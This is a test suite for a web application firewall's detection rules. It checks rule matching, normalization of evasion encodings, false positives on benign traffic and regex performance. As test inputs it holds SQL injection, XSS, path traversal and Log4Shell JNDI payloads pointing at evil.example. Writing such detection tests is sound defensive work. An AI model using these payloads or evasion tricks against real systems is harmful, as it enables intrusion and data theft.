import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import {
  compileRules,
  inspect,
  looksReDoSProne,
  normalize,
  validateRule,
  type Inspectable,
} from '../../src/sentinel/rules.js';

const core = JSON.parse(readFileSync(new URL('../../rules/core.json', import.meta.url), 'utf8'));
const rules = compileRules(core.rules.map(validateRule), 'core');

const req = (over: Partial<Inspectable>): Inspectable => ({
  path: '/rest/v1/items',
  query: '',
  body: '',
  headers: '',
  ua: 'Mozilla/5.0',
  auth: '',
  ...over,
});
const ids = (r: Inspectable) => inspect(rules, r).map((m) => m.ruleId);

test('every bundled rule is valid and unique', () => {
  const seen = new Set<string>();
  for (const r of core.rules) {
    assert.doesNotThrow(() => validateRule(r), r.id);
    assert.ok(!seen.has(r.id), `duplicate id ${r.id}`);
    seen.add(r.id);
    assert.ok(r.mitigation, `${r.id} needs a mitigation`);
  }
});

// The coverage corpus (rules/corpus.json): at least one real-world attack sample per rule. If a rule
// is edited and stops matching, this fails.
const corpus = JSON.parse(readFileSync(new URL('../../rules/corpus.json', import.meta.url), 'utf8'));
const sampleOf = (s: Record<string, string>): Partial<Inspectable> =>
  Object.fromEntries(Object.entries(s).filter(([k]) => k !== 'category' && k !== 'expect'));
const ATTACKS: Record<string, Partial<Inspectable>> = {};
for (const a of corpus.attacks) ATTACKS[a.expect] ??= sampleOf(a);

for (const rule of core.rules) {
  test(`rule ${rule.id} matches its attack sample`, () => {
    const sample = ATTACKS[rule.id];
    assert.ok(sample, `add an attack sample for ${rule.id} to ATTACKS`);
    assert.ok(ids(req(sample)).includes(rule.id), `${rule.id} did not match`);
  });
}

test('evasion tricks are normalized away', () => {
  assert.equal(normalize('%2527'), "'"); // double URL encoding
  assert.match(normalize('UN/**/ION SE/**/LECT'), /un ion se lect|union select/);
  assert.equal(normalize('＜ｓｃｒｉｐｔ＞'), '<script>'); // full-width unicode
  assert.equal(normalize('&#x3c;script&#62;'), '<script>'); // HTML entities
  assert.equal(normalize('\\u003cscript'), '<script');
  assert.ok(ids(req({ query: 'q=%253Cscript%253Ealert(1)' })).includes('xss-script'));
  assert.ok(ids(req({ query: "1'/**/UNION/**/SELECT/**/1" })).includes('sqli-union'));
});

test('one malformed percent sequence does not stop the rest of the field from being decoded', () => {
  assert.equal(normalize('pg%255Fsleep%25285%2529 %'), 'pg_sleep(5) %');
  assert.equal(normalize('%ff%2e%2e%2f'), '\u00ff../');
  // Each of these passed when an unrelated "%25" or "100%" stopped decoding.
  assert.ok(ids(req({ query: 'q\npg%255Fsleep%25285%2529\nz\n%25\n' })).length > 0);
  assert.ok(ids(req({ query: 'q\n%252e%252e%252fetc%252fpasswd\nz\n%25\n' })).length > 0);
  assert.ok(ids(req({ body: '{"a":"pg_sleep%2810%29","b":"100%"}' })).length > 0);
});

test('Log4Shell payloads in the User-Agent header are caught (the most common way they are sent)', () => {
  assert.ok(ids(req({ ua: '${jndi:ldap://evil.example/a}' })).includes('jndi-injection'));
  assert.ok(ids(req({ ua: '${${lower:j}ndi:ldap://evil.example/a}' })).includes('expr-lookup'));
  assert.deepEqual(
    ids(req({ ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15' })),
    [],
  );
});

// Realistic benign traffic must not trip blocking rules (score >= 5) — false positives lock out real users.
const BENIGN: Partial<Inspectable>[] = corpus.benign;

for (const [i, sample] of BENIGN.entries()) {
  test(`benign request #${i} is not blocked`, () => {
    const matches = inspect(rules, req(sample));
    const score = matches.reduce((n, m) => n + m.severity, 0);
    assert.ok(score < 5, `false positive (score ${score}): ${matches.map((m) => m.ruleId).join(', ')}`);
  });
}

// Each rule added with the OWASP-class coverage (P15) has a near miss: benign input that looks like its
// attack and must not match it at all.
const NEAR_MISSES: Record<string, Partial<Inspectable>[]> = {
  'sqli-union-probe': [{ query: 'q\nunion select committee minutes' }, { query: 'name\nilike.*union*' }],
  'sqli-pg-catalog': [{ query: 'q\npg admin catalog of products' }],
  'sqli-stacked-ddl': [
    { body: '{"message":"I\'m sure; let\'s drop the table tennis meeting"}' },
    { query: 'q\nthe cat and the dog; drop by later' },
  ],
  'sqli-time': [
    { body: '{"code":"await Promise.all([fetch(url), sleep(1000)])"}' },
    { body: '{"code":"import time\\ntime.sleep(1)"}' },
  ],
  'sqli-blind-boolean': [{ query: 'and\n(price.gte.10,price.lte.20)' }],
  'sqli-error-based': [{ body: '{"sql":"select cast(price as int) from items"}' }],
  'xss-handler-any': [{ body: '{"html":"<input type=\\"text\\" value=\\"one=two\\" data-online=\\"1\\">"}' }],
  'xss-attr-js': [{ body: '{"html":"<a href=\\"https://example.com/javascript-guide\\">guide</a>"}' }],
  'lfi-wrapper': [{ body: '{"text":"PHP is a language; see https://php.net/manual"}' }],
  'lfi-system-files': [
    { body: '{"note":"Windows path: C:\\\\Users\\\\me\\\\Documents\\\\notes.txt"}' },
    { query: 'file\n/etc/app/config.yml' },
  ],
  'rfi-remote-include': [{ query: 'redirect_to\nhttps://app.example.com/auth/callback?next=/dashboard' }],
  'deser-php': [{ body: '{"time":"O:12:30","ratio":"a:1"}' }],
  'deser-java': [{ body: '{"token":"xro0abcdefghijkl","class":"org.apache.commons.lang3.StringUtils"}' }],
  'deser-dotnet': [{ body: '{"$type":"MyApp.Models.Order, MyApp"}' }],
  'deser-node': [{ body: '{"fn":"function(){ return 1 }"}' }],
  'xxe-external-entity': [{ body: '<?xml version="1.0"?><!DOCTYPE note><note><to>Ann</to></note>' }],
  'xxe-expansion': [{ body: '<!DOCTYPE l [<!ENTITY a "x">]><l>&a;</l>' }],
  'http-smuggling': [
    { headers: 'transfer-encoding: chunked\ncontent-type: application/json' },
    { body: '{"doc":"Send GET /rest/v1/items to list items"}' },
  ],
  'crlf-unicode': [{ query: 'q\n嘍嘊 classical chinese' }],
  'ldap-injection': [{ query: 'select\ncount(*)\nor\n(a.eq.1,b.eq.2)' }],
  'xpath-injection': [{ body: '{"rust":"impl Foo { fn new() -> Self { Self::default() } }"}' }],
  'ssi-injection': [{ body: '{"html":"<!-- #region header --><h1>Hi</h1>"}' }],
  shellshock: [{ body: '{"code":"const f = function () { return; };"}' }],
  'session-fixation': [{ body: '{"cookie_policy":"We set a session cookie when you sign in."}' }],
  'null-byte': [{ query: 'q\n100% sure, 00 code' }, { path: '/storage/v1/object/public/a/file100.png' }],
  'overlong-utf8': [{ query: 'q\ncafé à la carte, voilà' }, { query: 'q\nनमस्ते दुनिया' }],
};

for (const [id, samples] of Object.entries(NEAR_MISSES)) {
  test(`rule ${id} does not match its near misses`, () => {
    assert.ok(
      core.rules.some((r: { id: string }) => r.id === id),
      `no rule ${id}`,
    );
    for (const s of samples) assert.ok(!ids(req(s)).includes(id), `${id} matched ${JSON.stringify(s)}`);
  });
}

test('clear, high-confidence SQL injection is blocked on its own; ambiguous forms are only logged', () => {
  const score = (s: Partial<Inspectable>) => inspect(rules, req(s)).reduce((n, m) => n + m.severity, 0);
  for (const q of [
    "1' UNION SELECT NULL,NULL--",
    'x union all select table_name from information_schema.tables',
    '0 union select relname from pg_catalog.pg_class',
    '1; DROP TABLE users',
    "1'; COPY (select '') TO PROGRAM 'id'--",
    '1 AND pg_sleep(10)',
  ])
    assert.ok(score({ query: `id\n${q}` }) >= 5, q);
  for (const q of ['union select committee minutes', 'the cat and the dog; drop by later', '5 AND 1=2'])
    assert.ok(score({ query: `q\n${q}` }) < 5, q);
});

test('null bytes are removed for matching but still detected', () => {
  assert.ok(ids(req({ query: 'q\nUN%00ION SELECT 1' })).includes('sqli-union'));
  for (const s of [{ path: '/a/shell.php%00.png' }, { query: 'f\nx\u0000y' }, { headers: 'x-name: a\\u0000b' }])
    assert.ok(ids(req(s)).includes('null-byte'), JSON.stringify(s));
});

test('ReDoS-prone patterns are rejected', () => {
  for (const p of ['(a+)+$', '(\\w*)*x', '(.*a){10}', '.*.*.*=']) assert.ok(looksReDoSProne(p), p);
  for (const p of ['\\bunion\\b', '(foo|bar)+', '[a-z]{1,40}']) assert.ok(!looksReDoSProne(p), p);
});

test('no bundled rule slows down on long runs of the characters it looks for (quadratic backtracking)', () => {
  // The ReDoS screen catches exponential patterns; this catches quadratic ones, such as \s* after a
  // newline in a body made of newlines.
  const units = ['\n', '\t\n', ' ', '\\', '<a ', '<a b="', 'union ', '; ', '\n;', '1 and ', '*)(', ')(|(', "'", '"'];
  const more = [
    '(',
    '[',
    ':',
    '/',
    '%00',
    'à',
    '() { ',
    '<!entity a ',
    'o:1:"',
    'http://1.1.1.1/',
    'transfer-encoding: ',
  ];
  for (const rule of rules)
    for (const unit of [...units, ...more]) {
      const s = unit.repeat(Math.ceil(65536 / unit.length)).slice(0, 65536);
      const start = performance.now();
      rule.re.test(s);
      const ms = performance.now() - start;
      assert.ok(ms < 150, `${rule.id} took ${Math.round(ms)} ms on ${JSON.stringify(unit)} x 64 KiB`);
    }
});

test('invalid rules are rejected with a reason', () => {
  const base = { id: 'ok-id', category: 'custom', severity: 3, targets: ['body'], pattern: 'x' };
  assert.doesNotThrow(() => validateRule(base));
  assert.throws(() => validateRule({ ...base, id: 'Bad Id' }), /bad id/);
  assert.throws(() => validateRule({ ...base, severity: 9 }), /severity/);
  assert.throws(() => validateRule({ ...base, targets: ['cookies'] }), /targets/);
  assert.throws(() => validateRule({ ...base, pattern: '(' }), /compile/);
});

test('inspection input is capped, so huge bodies cannot stall the server', () => {
  const huge = 'a'.repeat(5_000_000) + '<script>';
  const start = performance.now();
  inspect(rules, req({ body: huge }));
  assert.ok(performance.now() - start < 1000);
});

test('the whole coverage corpus: every attack detected by an enforced rule, no benign request blocked', async () => {
  const { runCoverage } = await import('../../src/sentinel/coverage.js');
  const r = runCoverage(rules, () => 'enforce', 5);
  assert.deepEqual(r.missed, []);
  assert.deepEqual(r.false_positives, []);
  assert.equal(r.detection_rate, 100);
  // A rule in observe mode or switched off opens a gap that coverage reports.
  const gap = runCoverage(
    rules,
    (id) => (id === 'probe-paths' ? 'observe' : id === 'scanner-ua' ? 'off' : 'enforce'),
    5,
  );
  assert.deepEqual(
    gap.missed.map((m) => [m.expected_rule, m.observed_only]),
    [
      ['scanner-ua', false],
      ['probe-paths', true],
    ],
  );
});
